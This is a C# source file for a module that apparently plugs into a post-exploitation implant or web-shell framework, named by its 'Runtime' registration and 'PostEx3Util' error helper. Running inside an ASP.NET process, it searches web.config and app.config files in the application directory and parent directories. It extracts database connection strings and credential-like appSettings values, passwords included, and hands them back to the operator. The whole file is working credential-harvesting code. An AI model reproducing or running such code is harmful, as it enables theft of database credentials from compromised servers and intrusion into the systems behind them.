using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class EnumDatabaseConnModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "enumdatabaseconn";
            o["typeName"] = "EnumDatabaseConnModule";
            o["methods"] = new string[] { "info", "run", "scan", "list" };
            o["description"] = "Enumerate database connection strings from web.config/app.config";
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args); }
        public object scan(IDictionary<string, object> args) { return Execute(args); }
        public object list(IDictionary<string, object> args) { return Execute(args); }

        private static object Execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<string> configPaths = new List<string>();
            List<object> connections = new List<object>();
            List<object> lines = new List<object>();
            StringBuilder output = new StringBuilder();
            try
            {
                string explicitPath = Util.StrArg(args, new string[] { "path", "config", "configPath", "file" }, "");
                if (explicitPath.Length > 0) AddConfigPath(configPaths, explicitPath);
                string baseDir = AppDomain.CurrentDomain.BaseDirectory;
                AddConfigPath(configPaths, AppDomain.CurrentDomain.SetupInformation.ConfigurationFile);
                AddConfigPath(configPaths, Path.Combine(baseDir ?? "", "web.config"));
                AddConfigPath(configPaths, Path.Combine(baseDir ?? "", "app.config"));
                try
                {
                    string appPath = HttpRuntime.AppDomainAppPath;
                    if (!string.IsNullOrEmpty(appPath)) AddConfigPath(configPaths, Path.Combine(appPath, "web.config"));
                }
                catch (Exception) { }
                try
                {
                    string appPath2 = (string)typeof(HttpRuntime).GetProperty("AppDomainAppPath", BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic).GetValue(null, null);
                    if (!string.IsNullOrEmpty(appPath2)) AddConfigPath(configPaths, Path.Combine(appPath2, "web.config"));
                }
                catch (Exception) { }
                string cur = baseDir;
                for (int depth = 0; depth < 5 && !string.IsNullOrEmpty(cur); depth++)
                {
                    AddConfigPath(configPaths, Path.Combine(cur, "web.config"));
                    try
                    {
                        DirectoryInfo di = Directory.GetParent(cur);
                        if (di == null) break;
                        cur = di.FullName;
                    }
                    catch (Exception) { break; }
                }
                if (configPaths.Count == 0)
                {
                    o["success"] = true;
                    o["module"] = "enumdatabaseconn";
                    o["configPaths"] = new string[0];
                    o["connections"] = connections;
                    o["lines"] = lines;
                    o["output"] = "Web.config not found";
                    o["totalFound"] = 0;
                    return o;
                }
                for (int i = 0; i < configPaths.Count; i++)
                {
                    string path = configPaths[i];
                    output.AppendLine("-------------------------------------------------------------");
                    output.AppendLine("Config: " + path);
                    output.AppendLine("-------------------------------------------------------------");
                    string[] all;
                    try { all = File.ReadAllLines(path); }
                    catch (Exception ex)
                    {
                        output.AppendLine("[!] read error: " + ex.Message);
                        continue;
                    }
                    for (int j = 0; j < all.Length; j++)
                    {
                        string line = all[j];
                        string low = line.ToLowerInvariant();
                        if (LooksLikeConnection(low))
                        {
                            Dictionary<string, object> item = new Dictionary<string, object>();
                            item["path"] = path;
                            item["line"] = j + 1;
                            item["text"] = line.Trim();
                            lines.Add(item);
                            output.AppendLine(line.Trim());
                        }
                    }
                    try
                    {
                        XmlDocument doc = new XmlDocument();
                        doc.XmlResolver = null;
                        doc.Load(path);
                        XmlNodeList adds = doc.SelectNodes("//connectionStrings/add");
                        if (adds != null)
                        {
                            for (int k = 0; k < adds.Count; k++)
                            {
                                XmlNode n = adds[k];
                                if (n.Attributes == null) continue;
                                Dictionary<string, object> c = new Dictionary<string, object>();
                                c["path"] = path;
                                c["name"] = XmlAttr(n, "name");
                                c["connectionString"] = XmlAttr(n, "connectionString");
                                c["providerName"] = XmlAttr(n, "providerName");
                                connections.Add(c);
                            }
                        }
                        XmlNodeList appAdds = doc.SelectNodes("//appSettings/add");
                        if (appAdds != null)
                        {
                            for (int k = 0; k < appAdds.Count; k++)
                            {
                                XmlNode n = appAdds[k];
                                if (n.Attributes == null) continue;
                                string key = XmlAttr(n, "key");
                                string val = XmlAttr(n, "value");
                                if (LooksLikeConnection(val.ToLowerInvariant()))
                                {
                                    Dictionary<string, object> c = new Dictionary<string, object>();
                                    c["path"] = path;
                                    c["name"] = key;
                                    c["connectionString"] = val;
                                    c["providerName"] = "appSettings";
                                    connections.Add(c);
                                }
                            }
                        }
                    }
                    catch (Exception) { }
                }
                for (int i = 0; i < connections.Count; i++)
                {
                    Dictionary<string, object> c = (Dictionary<string, object>)connections[i];
                    output.AppendLine("[connectionStrings] " + c["name"] + " = " + c["connectionString"]);
                }
                o["success"] = true;
                o["module"] = "enumdatabaseconn";
                o["configPaths"] = configPaths.ToArray();
                o["connections"] = connections;
                o["lines"] = lines;
                o["output"] = output.ToString();
                o["totalFound"] = lines.Count + connections.Count;
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("ENUMDB_ERROR", PostEx3Util.RootMessage(ex));
            }
        }

        private static void AddConfigPath(List<string> paths, string p)
        {
            if (string.IsNullOrEmpty(p)) return;
            try
            {
                string full = Path.GetFullPath(p);
                if (!File.Exists(full)) return;
                for (int i = 0; i < paths.Count; i++)
                {
                    if (string.Equals(paths[i], full, StringComparison.OrdinalIgnoreCase)) return;
                }
                paths.Add(full);
            }
            catch (Exception) { }
        }

        private static string XmlAttr(XmlNode n, string name)
        {
            XmlAttribute a = n.Attributes[name];
            return a == null ? "" : a.Value;
        }

        private static bool LooksLikeConnection(string low)
        {
            if (low.IndexOf("initial catalog") >= 0 && low.IndexOf("user id") >= 0 && low.IndexOf("password") >= 0) return true;
            if (low.IndexOf("server") >= 0 && low.IndexOf("uid") >= 0 && low.IndexOf("pwd") >= 0) return true;
            if (low.IndexOf("server") >= 0 && low.IndexOf("user") >= 0 && low.IndexOf("pwd") >= 0) return true;
            if (low.IndexOf("data source") >= 0 && low.IndexOf("uid") >= 0 && low.IndexOf("pwd") >= 0) return true;
            if (low.IndexOf("data source") >= 0 && low.IndexOf("user id") >= 0 && low.IndexOf("password") >= 0) return true;
            if (low.IndexOf("data source") >= 0 && low.IndexOf("integrated security") >= 0) return true;
            if (low.IndexOf("description") >= 0 && low.IndexOf("host") >= 0 && low.IndexOf("connect_data") >= 0) return true;
            return false;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("enumdatabaseconn", new EnumDatabaseConnModule());
        }
    }
}
